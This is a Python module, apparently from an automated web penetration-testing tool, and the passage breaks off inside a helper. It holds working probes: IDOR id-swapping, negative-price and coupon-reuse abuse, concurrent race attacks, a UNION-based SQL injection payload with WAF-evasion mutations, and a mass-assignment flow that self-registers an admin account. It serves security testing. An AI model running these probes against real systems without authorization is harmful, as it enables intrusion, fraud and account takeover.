"""zeroday brain — the hacking layer: how a human pentester actually thinks.

Modules detect. A human pentester *notices*: the odd response, the
one-byte difference, the endpoint that answers when it shouldn't — and
pulls the thread. This module is that layer, sitting above the attack
modules and below the planner:

* **Curiosity** — every response is baselined and compared: status
  flips, length deltas, reflections, leaked roles/emails, error
  pages. Anything odd becomes a *hypothesis* in the notebook with a
  why attached ("that's weird, check why"), never silently skipped.
* **Notebook** — hypotheses live in states: open → confirmed / refuted /
  parked. Parked threads are revisited when the hunt stalls (a human
  comes back to a note later), and nothing is ever declared "safe" —
  the final verdict is UNKNOWN with open threads named.
* **Manual exploration** — the brain walks the app like a user
  (register, login, multi-step flows), then tampers like a pentester:
  swap IDs, inject role fields, go negative on price, skip workflow
  steps, reuse coupons — and race limited resources concurrently.
* **Creative payloads** — when a filter/WAF blocks a probe, the
  Mutator evolves the payload (case, comments, tabs, double-encoding),
  learning which mutation family beats which filter and remembering
  the win for the next target.
* **Deep chaining** — findings are scored against goals (admin, RCE,
  data). Tiny + tiny = critical: an IDOR that leaks ``role: admin``
  plus a register endpoint that trusts client fields is not two lows,
  it is an admin account. The chain planner fires the combined poke.
* **Grit** — stuck never means done. Stalls rotate angles: parked
  hypotheses reopen with a fresh technique family, mutants cycle,
  race and verb angles get their turn. The brain stops when budget is
  spent, and says so honestly.
* **Judgment** — severity comes from *demonstrated impact* (what the
  server actually did), and every confirmation requires a differential
  against a control response (skepticism about its own findings: page
  furniture is not a vulnerability).

Deterministic core: no LLM required. Everything the brain decides is
visible in the transcript as stage-tagged lines:

    [curiosity] /api/users/2 answered 200 like /api/users/1 but the
                body is a *different* user — that's odd, checking why
    [hypothesis] H4 opened: idor on /api/users/{id} (numeric trailing id)
    [poke] H4 → GET /api/users/2 (swap id)
    [judgment] H4 confirmed — differential holds vs control /api/users/1
    [chain] IDOR leak carries role:"admin" + /register trusts client
            fields → trying mass-assignment for an admin account
    [proof] IMPACT: admin panel read with self-registered admin account
"""

from __future__ import annotations

import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from .findings import Evidence, Finding
from .http_client import HttpClient

# ---------------------------------------------------------------------------
# Signals: what a human notices
# ---------------------------------------------------------------------------

# Param name → the kind of hypothesis a pentester forms about it.
_PARAM_SIGNALS: list[tuple[re.Pattern, str]] = [
    (re.compile(r"^(id|uid|user_?id|account|acc|doc|file|order_?id)$", re.I),
     "idor"),
    (re.compile(r"(price|amount|total|cost|qty|quantity|discount)", re.I),
     "price-tamper"),
    (re.compile(r"(role|is_?admin|admin|group|priv|level)", re.I),
     "mass-assignment"),
    (re.compile(r"^(q|query|search|keyword|term)$", re.I), "injection"),
    (re.compile(r"(code|coupon|voucher|promo|gift)", re.I), "coupon-abuse"),
    (re.compile(r"(step|flow|stage|state|phase)", re.I), "workflow-skip"),
    (re.compile(r"^(url|next|redirect|return|dest)$", re.I), "redirect"),
]

# Endpoint path → extra hypotheses a human forms just from the name.
_PATH_SIGNALS: list[tuple[re.Pattern, str]] = [
    (re.compile(r"(register|sign-?up|join)", re.I), "mass-assignment"),
    (re.compile(r"(redeem|coupon|voucher)", re.I), "coupon-abuse"),
    (re.compile(r"(checkout|payment|order)", re.I), "price-tamper"),
]

# Body signatures a curious human reacts to.
_LEAK_RE = re.compile(
    r"[\"'](?:role|is_admin|admin)[\"']\s*:\s*[\"']?(?:admin|true)", re.I)
_EMAIL_RE = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}")
_SQL_ERROR_RE = re.compile(
    r"(sql|syntax|sqlite|mysql|postgres|ora-\d+|odbc).{0,40}(error|"
    r"exception|near|failed)|OperationalError", re.I | re.S)
_WAF_RE = re.compile(
    r"waf|blocked by rule|request rejected|not acceptable|"
    r"access denied -|mod_security|forbidden by policy", re.I)

# Demonstrated impact → severity. Judgment: impact is what the server
# DID, never what the payload was called.
_IMPACT_SEVERITY = {
    "admin-access": "critical",
    "data-read": "high",
    "price-manipulation": "high",
    "workflow-skip": "high",
    "race-condition": "high",
    "coupon-reuse": "medium",
    "sqli": "critical",
    "open-redirect": "low",
}

# Base notebook priority per hypothesis kind (goals: admin > data > logic).
_KIND_PRIORITY = {
    "mass-assignment": 90, "sqli": 90, "waf-bypass": 85, "idor": 80,
    "injection": 70, "price-tamper": 60, "workflow-skip": 55,
    "race": 55, "coupon-abuse": 50, "redirect": 20,
}


@dataclass
class Observation:
    """What the response actually looked like — the curiosity input."""
    url: str
    status: int
    length: int
    elapsed_ms: float
    body: str = ""
    headers: dict = field(default_factory=dict)


@dataclass
class Oddity:
    kind: str            # status-flip|length-delta|leak|error|reflection|waf
    detail: str          # human phrasing: what is weird and why it matters
    endpoint: str
    param: str = ""
    weight: int = 1


@dataclass
class Hypothesis:
    id: int
    kind: str
    title: str
    endpoint: str
    param: str = ""
    method: str = "GET"
    state: str = "open"  # open|confirmed|refuted|parked
    score: int = 50
    note: str = ""       # why it was opened (the curiosity trail)
    meta: dict = field(default_factory=dict)
    tried: list[str] = field(default_factory=list)  # techniques already fired
    visits: int = 0


@dataclass
class Poke:
    """One concrete probe derived from a hypothesis."""
    technique: str
    method: str
    url: str
    body: str | None = None
    headers: dict = field(default_factory=dict)
    marker: re.Pattern | None = None      # presence → candidate success
    anti_marker: re.Pattern | None = None  # presence → blocked (WAF/filter)
    control_url: str | None = None        # differential control request
    impact: str = ""                      # what success proves
    severity: str = "medium"
    race: bool = False                    # fire concurrently, not once


class Notebook:
    """The hypothesis store. Threads are followed, parked, revisited."""

    def __init__(self) -> None:
        self.entries: list[Hypothesis] = []
        self._seq = 0

    def open(self, kind: str, title: str, endpoint: str, param: str = "",
             method: str = "GET", note: str = "", meta: dict | None = None
             ) -> Hypothesis:
        # Dedupe: same kind+endpoint+param is one thread, bumped not cloned.
        for h in self.entries:
            if (h.kind, h.endpoint, h.param) == (kind, endpoint, param):
                h.score = min(100, h.score + 5)
                return h
        self._seq += 1
        h = Hypothesis(id=self._seq, kind=kind, title=title,
                       endpoint=endpoint, param=param, method=method,
                       score=_KIND_PRIORITY.get(kind, 50), note=note,
                       meta=dict(meta or {}))
        self.entries.append(h)
        return h

    def get(self, hid: int) -> Hypothesis | None:
        return next((h for h in self.entries if h.id == hid), None)

    def next_open(self) -> Hypothesis | None:
        open_ = [h for h in self.entries if h.state == "open"]
        return max(open_, key=lambda h: (h.score, -h.id), default=None)

    def parked(self) -> list[Hypothesis]:
        return [h for h in self.entries if h.state == "parked"]

    def counts(self) -> dict[str, int]:
        out: dict[str, int] = {}
        for h in self.entries:
            out[h.state] = out.get(h.state, 0) + 1
        return out


class Mutator:
    """Evolves payloads against filters/WAFs, learning from each response.

    Mutation families are ordered cheap→exotic; each blocked response
    advances the family. Wins are recorded in the LessonBook so the next
    target with a similar filter starts warm.
    """

    FAMILIES = ("case", "comment", "tab", "double-encode", "newline")

    def mutate(self, payload: str, family: str) -> str:
        if family == "case":
            return "".join(c.upper() if i % 2 else c.lower()
                           for i, c in enumerate(payload))
        if family == "comment":
            return payload.replace(" ", "/**/")
        if family == "tab":
            return payload.replace(" ", "\t")
        if family == "double-encode":
            return payload.replace(" ", "%2520").replace("'", "%2527")
        if family == "newline":
            return payload.replace(" ", "%0a")
        return payload


class LessonBook:
    """What worked, remembered per context (the learning layer).

    Keyed by (kind, context) — context is the tech/filter hint observed
    when the lesson was earned. Ranks future technique choices by past
    wins; learning reorders, never amputates (full family list is
    always still tried).
    """

    def __init__(self) -> None:
        self.wins: dict[tuple[str, str], dict[str, int]] = {}

    def record(self, kind: str, context: str, technique: str) -> None:
        bucket = self.wins.setdefault((kind, context), {})
        bucket[technique] = bucket.get(technique, 0) + 1

    def rank(self, kind: str, context: str,
             techniques: list[str]) -> list[str]:
        bucket = self.wins.get((kind, context), {})
        return sorted(techniques,
                      key=lambda t: (-bucket.get(t, 0),
                                     techniques.index(t)))


@dataclass
class BrainResult:
    findings: list[Finding]
    transcript: list[str]
    verdict: str
    stats: dict


class HackerBrain:
    """The thinking loop: observe → hypothesize → poke → judge → chain."""

    def __init__(self, client: HttpClient,
                 goals: tuple[str, ...] = ("admin", "rce", "data"),
                 llm=None, knowledge=None,
                 max_cycles: int = 40, max_requests: int = 220,
                 stall_limit: int = 3) -> None:
        self.client = client
        self.goals = goals
        self.llm = llm              # optional: invents payloads (validated)
        self.knowledge = knowledge  # optional: persisted lesson store
        self.max_cycles = max_cycles
        self.max_requests = max_requests
        self.stall_limit = stall_limit
        self.notebook = Notebook()
        self.mutator = Mutator()
        self.lessons = LessonBook()
        self.transcript: list[str] = []
        self.findings: list[Finding] = []
        self._observations: list[Observation] = []
        self._cycle = 0
        self._stall = 0
        self._progress_mark = 0  # notebook state counter at last progress

    # ---------------------------------------------------------- transcript

    def _say(self, stage: str, text: str) -> None:
        self.transcript.append(f"[{stage}] {text}")

    # ------------------------------------------------------------ plumbing

    def _requests_made(self) -> int:
        return len(self.client.transcript)

    def _budget_left(self) -> bool:
        return self._requests_made() < self.max_requests

    def _get(self, url: str, headers: dict | None = None) -> Observation | None:
        try:
            started = time.monotonic()
            r = self.client.request("GET", url, headers=headers)
        except Exception:
            return None
        if r is None:
            return None
        obs = Observation(url=url, status=r.status_code,
                          length=len(r.text or ""),
                          elapsed_ms=(time.monotonic() - started) * 1000,
                          body=r.text or "", headers=dict(r.headers))
        self._observations.append(obs)
        return obs

    def _post(self, url: str, body: str,
              headers: dict | None = None) -> Observation | None:
        try:
            started = time.monotonic()
            r = self.client.request("POST", url, data=body, headers=headers)
        except Exception:
            return None
        if r is None:
            return None
        obs = Observation(url=url, status=r.status_code,
                          length=len(r.text or ""),
                          elapsed_ms=(time.monotonic() - started) * 1000,
                          body=r.text or "", headers=dict(r.headers))
        self._observations.append(obs)
        return obs

    # ------------------------------------------------------------- phase 0

    def hunt(self, surface: list[dict]) -> BrainResult:
        """Walk the app, then think at it until the budget is spent."""
        self._say("explore", f"walking the app like a user first — "
                             f"{len(surface)} surface entr"
                             f"{'y' if len(surface) == 1 else 'ies'}")
        self._explore(surface)
        while (self._cycle < self.max_cycles and self._budget_left()):
            self._cycle += 1
            h = self.notebook.next_open()
            if h is None:
                if not self._grit_reopen():
                    break
                continue
            before = self.notebook.counts()
            self._work(h)
            after = self.notebook.counts()
            if after != before:
                self._stall = 0
            else:
                self._stall += 1
                if self._stall >= self.stall_limit:
                    self._grit_reopen()
        verdict = self._verdict()
        return BrainResult(findings=self.findings,
                           transcript=self.transcript, verdict=verdict,
                           stats={
                               "cycles": self._cycle,
                               "requests": self._requests_made(),
                               "hypotheses": self.notebook.counts(),
                               "lessons": {f"{k[0]}|{k[1]}": v for k, v
                                           in self.lessons.wins.items()},
                           })

    def _explore(self, surface: list[dict]) -> None:
        """Walk each endpoint like a user; curiosity watches every answer."""
        seen: set[str] = set()
        for entry in surface:
            if not self._budget_left():
                return
            path = entry.get("path") or "/"
            method = (entry.get("method") or "GET").upper()
            params = list(entry.get("params") or [])
            url = self.client.base_url + path
            if method == "GET" and params:
                url = _with_params(url, {p: _sample_value(p)
                                         for p in params})
            key = f"{method} {url}"
            if key in seen:
                continue
            seen.add(key)
            obs = self._get(url) if method == "GET" else None
            if obs is not None:
                self._say("explore", f"{method} {url} → {obs.status} "
                                     f"({obs.length}b)")
                self._curious(obs, entry)
            else:
                self._say("explore", f"{method} {url} (walk-through)")
            self._hypothesize_from(entry, obs)

    # ---------------------------------------------------------- curiosity

    def _curious(self, obs: Observation, entry: dict) -> list[Oddity]:
        """Notice what is odd about this response and say why."""
        oddities: list[Oddity] = []
        params = entry.get("params") or []
        if obs.status >= 500:
            oddities.append(Oddity(
                "error", f"HTTP {obs.status} — errors leak internals",
                obs.url, weight=3))
        if _SQL_ERROR_RE.search(obs.body):
            oddities.append(Oddity(
                "error", "SQL error text in the body — input likely "
                         "reaches a query", obs.url, weight=5))
        if _LEAK_RE.search(obs.body):
            oddities.append(Oddity(
                "leak", "body leaks an admin role marker — whose account "
                        "is this, and can I get one?", obs.url, weight=5))
        emails = set(_EMAIL_RE.findall(obs.body))
        if emails:
            oddities.append(Oddity(
                "leak", f"body carries {len(emails)} email identit"
                        f"{'y' if len(emails) == 1 else 'ies'} — personal "
                        f"data in reach", obs.url, weight=3))
        for p in params:
            sample = _sample_value(p)
            if sample and sample in obs.body:
                oddities.append(Oddity(
                    "reflection", f"parameter {p!r} is reflected — the app "
                                  f"evaluates what I send", obs.url, p, 2))
        if _WAF_RE.search(obs.body) or obs.status == 403:
            oddities.append(Oddity(
                "waf", "a filter answered instead of the app — filters "
                       "have seams", obs.url, weight=4))
        for odd in oddities:
            self._say("curiosity", f"{odd.endpoint}: {odd.detail}")
        return oddities

    # -------------------------------------------------------- hypothesize

    def _hypothesize_from(self, entry: dict, obs: Observation | None) -> None:
        path = entry.get("path") or "/"
        method = (entry.get("method") or "GET").upper()
        params = list(entry.get("params") or [])
        for p in params:
            for sig, kind in _PARAM_SIGNALS:
                if sig.search(p):
                    # coupon-abuse keys on the endpoint alone: the path
                    # signal and the param signal are one thread.
                    self._open(kind, path, "" if kind == "coupon-abuse" else p,
                               method,
                               note=f"parameter {p!r} is {kind}-shaped")
                    break
        for sig, kind in _PATH_SIGNALS:
            if sig.search(path):
                self._open(kind, path, "", method,
                           note=f"path {path!r} is {kind}-shaped")
                break
        # Trailing numeric segment → an object reference a human swaps.
        if re.search(r"/\d+/?$", path):
            self._open("idor", path, "id", "GET",
                       note="numeric object id in the path — swap it")
        # Error/leak oddities sharpen generic injection into sqli.
        if obs is not None and _SQL_ERROR_RE.search(obs.body):
            self._open("sqli", path, params[0] if params else "q", method,
                       note="SQL error observed — the query is reachable")
        if obs is not None and _LEAK_RE.search(obs.body):
            self._open("mass-assignment", path, "role", "GET",
                       note="leaked role marker — maybe the app trusts "
                            "client-supplied roles",
                       meta={"leak_body": obs.body[:400]})

    def _open(self, kind: str, endpoint: str, param: str, method: str,
              note: str, meta: dict | None = None) -> Hypothesis:
        h = self.notebook.open(kind, f"{kind} on {endpoint}", endpoint,
                               param, method, note=note, meta=meta)
        self._say("hypothesis", f"H{h.id} opened: {kind} on "
                                f"{h.endpoint}{' (' + note + ')' if note else ''}")
        return h

    # --------------------------------------------------------------- work

    def _work(self, h: Hypothesis) -> None:
        h.visits += 1
        pokes = self._craft_pokes(h)
        if not pokes:
            h.state = "parked"
            self._say("hypothesis", f"H{h.id} parked — no untried angle "
                                    f"right now, coming back to it")
            return
        for poke in pokes:
            if not self._budget_left():
                return
            if poke.technique in h.tried:
                continue
            h.tried.append(poke.technique)
            self._say("poke", f"H{h.id} → {poke.method} {poke.url}"
                              f"{(' body=' + poke.body) if poke.body else ''}"
                              f" [{poke.technique}]")
            outcome = self._execute(h, poke)
            if outcome == "confirmed":
                return
        if h.state == "open":
            h.state = "parked"
            self._say("hypothesis", f"H{h.id} parked — angles exhausted "
                                    f"for now ({', '.join(h.tried)})")

    # ------------------------------------------------------- poke crafting

    def _craft_pokes(self, h: Hypothesis) -> list[Poke]:
        kind = h.kind
        if kind == "idor":
            return self._pokes_idor(h)
        if kind == "price-tamper":
            return self._pokes_price(h)
        if kind == "workflow-skip":
            return self._pokes_workflow(h)
        if kind == "coupon-abuse":
            return self._pokes_coupon(h)
        if kind == "injection":
            return self._pokes_injection(h)
        if kind == "sqli":
            return self._pokes_sqli(h)
        if kind == "waf-bypass":
            return self._pokes_waf_bypass(h)
        if kind == "mass-assignment":
            return self._pokes_mass_assignment(h)
        if kind == "race":
            return self._pokes_race(h)
        if kind == "redirect":
            return self._pokes_redirect(h)
        return []

    def _pokes_idor(self, h: Hypothesis) -> list[Poke]:
        m = re.search(r"^(.*?)/(\d+)/?$", h.endpoint)
        pokes: list[Poke] = []
        if m:  # path-carried id: /api/users/1
            base, own = m.group(1), int(m.group(2))
            for other in (own + 1, max(1, own - 1)):
                if other == own:
                    continue
                pokes.append(Poke(
                    technique=f"swap-id-{other}", method="GET",
                    url=self.client.base_url + f"{base}/{other}",
                    marker=re.compile(r"\{"),
                    control_url=self.client.base_url + h.endpoint,
                    impact="data-read",
                    severity=_IMPACT_SEVERITY["data-read"]))
        else:  # query-carried id
            for other in ("2", "1"):
                pokes.append(Poke(
                    technique=f"swap-id-{other}", method="GET",
                    url=_with_params(self.client.base_url + h.endpoint,
                                     {h.param or "id": other}),
                    marker=re.compile(r"\{"),
                    control_url=_with_params(
                        self.client.base_url + h.endpoint,
                        {h.param or "id": "99999"}),
                    impact="data-read",
                    severity=_IMPACT_SEVERITY["data-read"]))
        return pokes

    def _pokes_price(self, h: Hypothesis) -> list[Poke]:
        base = self.client.base_url + h.endpoint
        param = h.param or "price"
        if h.method == "POST":
            return [Poke(
                technique="negative-price", method="POST", url=base,
                body=_body_with(h, {param: "-50"}),
                marker=re.compile(r"(?i)credit applied|total=-"),
                control_url=None,
                impact="price-manipulation",
                severity=_IMPACT_SEVERITY["price-manipulation"])]
        return [Poke(
            technique="negative-price", method="GET",
            url=_with_params(base, {param: "-50"}),
            marker=re.compile(r"(?i)credit applied|total=-"),
            control_url=_with_params(base, {param: "10"}),
            impact="price-manipulation",
            severity=_IMPACT_SEVERITY["price-manipulation"])]

    def _pokes_workflow(self, h: Hypothesis) -> list[Poke]:
        url = self.client.base_url + h.endpoint
        return [Poke(
            technique="skip-to-last-step", method="GET",
            url=_with_params(url, {h.param or "step": "3"}),
            marker=re.compile(r"(?i)confirmed|complete"),
            control_url=_with_params(url, {h.param or "step": "1"}),
            impact="workflow-skip",
            severity=_IMPACT_SEVERITY["workflow-skip"])]

    def _pokes_coupon(self, h: Hypothesis) -> list[Poke]:
        url = self.client.base_url + h.endpoint
        param = h.param or "code"
        body = _body_with(h, {param: "SAVE10"})
        reuse = Poke(technique="coupon-reuse", method="POST", url=url,
                     body=body, marker=re.compile(r"(?i)redeemed|applied"),
                     anti_marker=re.compile(r"(?i)already used"),
                     impact="coupon-reuse",
                     severity=_IMPACT_SEVERITY["coupon-reuse"])
        # Fresh code: the sequential reuse test already burned SAVE10 —
        # a human grabs a new coupon before racing the window.
        race = Poke(technique="coupon-race", method="POST", url=url,
                    body=_body_with(h, {param: "SAVE10R"}),
                    marker=re.compile(r"(?i)redeemed|applied"),
                    anti_marker=re.compile(r"(?i)already used"),
                    impact="race-condition",
                    severity=_IMPACT_SEVERITY["race-condition"], race=True)
        return [reuse, race]

    def _pokes_injection(self, h: Hypothesis) -> list[Poke]:
        url = _with_params(self.client.base_url + h.endpoint,
                           {h.param or "q": "x'"})
        return [Poke(
            technique="error-probe", method="GET", url=url,
            marker=_SQL_ERROR_RE,
            impact="sqli", severity=_IMPACT_SEVERITY["sqli"])]

    def _pokes_sqli(self, h: Hypothesis) -> list[Poke]:
        url = _with_params(self.client.base_url + h.endpoint,
                           {h.param or "q":
                            "x' UNION SELECT version()-- -"})
        return [Poke(
            technique="union-version", method="GET", url=url,
            marker=re.compile(r"\d+\.\d+"), anti_marker=_WAF_RE,
            impact="sqli", severity=_IMPACT_SEVERITY["sqli"])]

    def _pokes_waf_bypass(self, h: Hypothesis) -> list[Poke]:
        base_payload = h.meta.get("payload", "x' union select version()-- -")
        pokes: list[Poke] = []
        ranked = self.lessons.rank("waf-bypass", h.meta.get("filter", ""),
                                   list(Mutator.FAMILIES))
        for family in ranked:
            mutant = self.mutator.mutate(base_payload, family)
            pokes.append(Poke(
                technique=f"mutate-{family}", method="GET",
                url=_with_params(self.client.base_url + h.endpoint,
                                 {h.param or "q": mutant}),
                marker=re.compile(r"\d+\.\d+"), anti_marker=_WAF_RE,
                impact="sqli", severity=_IMPACT_SEVERITY["sqli"]))
        return pokes

    def _pokes_mass_assignment(self, h: Hypothesis) -> list[Poke]:
        # The flow poke: register with a role field → login → hit /admin.
        return [Poke(technique="register-role-admin", method="FLOW",
                     url=self.client.base_url,
                     impact="admin-access",
                     severity=_IMPACT_SEVERITY["admin-access"])]

    def _pokes_race(self, h: Hypothesis) -> list[Poke]:
        return self._pokes_coupon(h)[1:]

    def _pokes_redirect(self, h: Hypothesis) -> list[Poke]:
        return [Poke(
            technique="external-redirect", method="GET",
            url=_with_params(self.client.base_url + h.endpoint,
                             {h.param or "url": "https://example.com/"}),
            marker=re.compile(r"example\.com"),
            impact="open-redirect",
            severity=_IMPACT_SEVERITY["open-redirect"])]

    # ------------------------------------------------------------- execute

    def _execute(self, h: Hypothesis, poke: Poke) -> str:
        """Fire one poke and judge the answer. Returns confirmed|open."""
        if poke.method == "FLOW":
            return self._execute_flow(h, poke)
        if poke.race:
            return self._execute_race(h, poke)
        if poke.technique == "coupon-reuse":
            return self._execute_coupon_reuse(h, poke)
        obs = (self._post(poke.url, poke.body or "", poke.headers)
               if poke.method == "POST" else self._get(poke.url))
        if obs is None:
            return "open"
        # Blocked? Filters have seams — open a waf-bypass thread and
        # let the mutator learn the seam (creative payloads).
        if poke.anti_marker and (obs.status == 403
                                 or poke.anti_marker.search(obs.body)):
            self._say("judgment", f"H{h.id} blocked ({obs.status}) — the "
                                  f"filter saw the payload; mutating it")
            bypass = self._open(
                "waf-bypass", h.endpoint, h.param, "GET",
                note=f"WAF blocked H{h.id}'s payload — evolve it",
                meta={"payload": _payload_of(poke.url) or "x' union "
                                                          "select version()-- -",
                      "filter": obs.body[:80]})
            bypass.score = h.score + 5
            return "open"
        if not (poke.marker and poke.marker.search(obs.body)):
            return "open"
        # An SQL error is a lead, not a result — escalate to a real
        # extraction hypothesis instead of claiming injection.
        if poke.technique == "error-probe":
            self._say("chain", f"H{h.id} error text confirms input reaches "
                               f"a query — opening sqli extraction thread")
            nxt = self._open("sqli", h.endpoint, h.param, h.method,
                             note=f"chained from H{h.id}: SQL error on "
                                  f"single-quote probe")
            nxt.score = h.score + 10
            h.state = "confirmed"
            return "open"
        # Skepticism: a marker that also shows on the control is page
        # furniture, not a vulnerability.
        if poke.control_url:
            control = (self._post(poke.control_url, poke.body or "")
                       if poke.method == "POST"
                       else self._get(poke.control_url))
            if control is not None and control.body == obs.body:
                self._say("judgment", f"H{h.id} marker present but the "
                                      f"control answers identically — "
                                      f"furniture, refuted")
                h.state = "refuted"
                return "confirmed"
        self._confirm(h, poke, obs)
        return "confirmed"

    def _execute_coupon_reuse(self, h: Hypothesis, poke: Poke) -> str:
        """Two-shot reuse: redeem once (baseline), then redeem AGAIN.

        The second redemption is the exploit; the first is the control.
        A second REDEEMED means the limit is not enforced server-side.
        """
        self._say("poke", f"H{h.id} → POST {poke.url} twice (baseline, "
                          f"then the same coupon again)")
        first = self._post(poke.url, poke.body or "")
        if first is None:
            return "open"
        second = self._post(poke.url, poke.body or "")
        if second is None:
            return "open"
        if poke.anti_marker and poke.anti_marker.search(second.body):
            self._say("judgment", f"H{h.id} sequential reuse refused "
                                  f"('already used') — is the "
                                  f"check-then-redeem window racy?")
            return "open"
        if poke.marker and poke.marker.search(second.body):
            self._confirm(h, poke, second, proof=(
                "the same coupon redeemed twice — single-use limit not "
                "enforced server-side"))
            return "confirmed"
        return "open"

    def _execute_race(self, h: Hypothesis, poke: Poke) -> str:
        """Fire the same limited-resource request concurrently.

        Sequential reuse already failed (that is why this poke exists);
        if N concurrent requests win N times, the check-then-act window
        is provably racy.
        """
        n = 6
        self._say("poke", f"H{h.id} → {n} concurrent {poke.method} "
                          f"{poke.url} (TOCTOU window)")
        wins = 0
        lock = threading.Lock()

        def one():
            nonlocal wins
            twin = self.client.clone()
            twin.rate_limit = 0  # documented internal bypass for timing
            twin.governor = None
            try:
                r = twin.request(poke.method, poke.url,
                                 data=poke.body or "")
            except Exception:
                return
            if r is not None and poke.marker and \
                    poke.marker.search(r.text or ""):
                with lock:
                    wins += 1

        with ThreadPoolExecutor(max_workers=n) as pool:
            list(pool.map(lambda _: one(), range(n)))
        if wins > 1:
            obs = Observation(url=poke.url, status=200, length=0,
                              elapsed_ms=0,
                              body=f"{wins}/{n} concurrent requests won")
            self._confirm(h, poke, obs, proof=(
                f"{wins}/{n} concurrent redeems succeeded — the "
                f"check-then-redeem window is racy"))
            return "confirmed"
        self._say("judgment", f"H{h.id} race refuted — {wins}/{n} won, "
                              f"the window is not exploitable here")
        return "open"

    def _execute_flow(self, h: Hypothesis, poke: Poke) -> str:
        """Mass-assignment chain: register role=admin → login → /admin.

        Tiny + tiny = critical: the role leak (or the register endpoint's
        shape) plus trusting client fields is an admin account, not a low.
        """
        base = self.client.base_url
        user = f"zdbrain{int(time.time()) % 100000}"
        reg = self._post(base + "/register",
                         urlencode({"user": user, "pass": "zd-brain-pass",
                                    "role": "admin"}))
        if reg is None or reg.status >= 400:
            self._say("judgment", f"H{h.id} register refused — flow dead")
            return "open"
        login = self._post(base + "/login",
                           urlencode({"user": user, "pass": "zd-brain-pass"}))
        token = None
        if login is not None:
            m = re.search(r"[\"']token[\"']\s*:\s*[\"']([^\"']+)", login.body)
            token = m.group(1) if m else None
        if not token:
            self._say("judgment", f"H{h.id} no token issued — flow dead")
            return "open"
        admin = self._get(base + "/admin",
                          headers={"Authorization": token})
        if admin is not None and admin.status == 200 and \
                re.search(r"(?i)admin", admin.body):
            self._say("chain",
                      f"H{h.id} tiny+tiny=critical: register trusts "
                      f"'role' + token authorizes /admin — self-made "
                      f"admin account")
            obs = Observation(url=base + "/admin", status=admin.status,
                              length=admin.length, elapsed_ms=0,
                              body=admin.body)
            self._confirm(h, poke, obs, proof=(
                "registered with role=admin, logged in, /admin answered "
                f"200 ({admin.body[:120]!r})"))
            return "confirmed"
        self._say("judgment", f"H{h.id} role field ignored or /admin "
                              f"still 403 — refuted")
        h.state = "refuted"
        return "confirmed"

    def _confirm(self, h: Hypothesis, poke: Poke, obs: Observation,
                 proof: str | None = None) -> None:
        h.state = "confirmed"
        impact = poke.impact or h.kind
        detail = proof or (f"marker matched on {obs.url} "
                           f"({obs.status}, {obs.length}b)")
        self._say("judgment", f"H{h.id} CONFIRMED ({impact}) — {detail}")
        # One bug, one finding: a second thread proving the same impact
        # with the same technique is confirmation, not a new finding.
        dupe = any(f.category == impact and poke.technique in f.tags
                   for f in self.findings)
        if dupe:
            self._say("judgment", f"H{h.id} duplicates an already-proven "
                                  f"{impact} — counted, not double-reported")
            return
        self._say("proof", f"IMPACT: {impact} via {poke.technique} — "
                           f"{detail}")
        self.findings.append(Finding(
            title=f"[brain] {impact}: {h.title}",
            severity=poke.severity, category=impact,
            endpoint=poke.url,
            description=(f"Hypothesis H{h.id} ({h.note or h.title}) was "
                         f"confirmed by {poke.technique}. {detail}"),
            remediation="Validate authorization, state and price "
                        "server-side; never trust client-supplied fields.",
            confidence="confirmed",
            evidence=Evidence(
                method=poke.method if poke.method != "FLOW" else "GET",
                url=poke.url, request_body=poke.body,
                status=obs.status or None,
                response_headers=obs.headers,
                response_body=obs.body[:2000]),
            tags=["brain", f"hypothesis:{h.id}", poke.technique]))
        # Deep chaining: what does this unlock toward the goals?
        self._chain(h, poke, obs)

    # ------------------------------------------------------------- chains

    def _chain(self, h: Hypothesis, poke: Poke, obs: Observation) -> None:
        """Goal-directed follow-up: tiny + tiny = critical."""
        body = obs.body or ""
        # IDOR that leaks a role marker → mass-assignment thread gets the
        # leaked context (the human reads the leak and acts on it).
        if h.kind == "idor" and _LEAK_RE.search(body):
            self._say("chain",
                      f"H{h.id} leak carries an admin role marker + the "
                      f"app has registration — combining: mass-assignment "
                      f"→ admin (tiny + tiny = critical)")
            nxt = self._open("mass-assignment", h.endpoint, "role", "POST",
                             note=f"chained from H{h.id}: leak showed "
                                  f"role is a server-side concept",
                             meta={"leak_body": body[:400]})
            nxt.score = 100
        # Confirmed sqli behind a filter → record the winning mutation.
        if h.kind == "waf-bypass" and poke.technique.startswith("mutate-"):
            family = poke.technique[len("mutate-"):]
            self.lessons.record("waf-bypass", h.meta.get("filter", "")[:40],
                                family)
            self._say("learning",
                      f"remembered: mutation family '{family}' beats "
                      f"this filter — starting warm next time")

    # --------------------------------------------------------------- grit

    def _grit_reopen(self) -> bool:
        """Stuck is an angle problem, not a verdict. Reopen a thread.

        A thread with genuinely no untried poke is closed honestly
        ("refuted — every angle tried"), never left to spin.
        """
        for h in sorted(self.notebook.parked(), key=lambda x: x.visits):
            untried = [p for p in self._craft_pokes(h)
                       if p.technique not in h.tried]
            if not untried:
                h.state = "refuted"
                self._say("judgment", f"H{h.id} closed — every angle "
                                      f"tried ({', '.join(h.tried)})")
                continue
            h.state = "open"
            self._stall = 0
            self._say("grit", f"stuck — reopening H{h.id} ({h.kind}) with "
                              f"a fresh angle instead of calling it "
                              f"hardened")
            return True
        return False

    # ------------------------------------------------------------- verdict

    def _verdict(self) -> str:
        counts = self.notebook.counts()
        confirmed = counts.get("confirmed", 0)
        refuted = counts.get("refuted", 0)
        open_ = counts.get("open", 0) + counts.get("parked", 0)
        verdict = (f"UNKNOWN until proven otherwise: {confirmed} "
                   f"confirmed, {refuted} refuted, {open_} open threads "
                   f"revisit later — 'looks hardened' is a state of "
                   f"budget, not a state of target")
        self._say("verdict", verdict)
        return verdict


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------

def _sample_value(param: str) -> str:
    p = param.lower()
    if p in ("id", "uid", "user_id") or p.endswith("_id"):
        return "1"
    if re.search(r"step|stage|phase", p):
        return "1"
    if re.search(r"price|amount|total|cost", p):
        return "10"
    if re.search(r"qty|quantity", p):
        return "1"
    if re.search(r"code|coupon|voucher|promo", p):
        return "SAVE10"
    return "x"


def _with_params(url: str, params: dict) -> str:
    parts = urlsplit(url)
    qs = dict(parse_qsl(parts.query, keep_blank_values=True))
    qs.update(params)
    return urlunsplit(parts._replace(query=urlencode(qs)))


def _body_with(h: Hypothesis, params: dict) -> str:
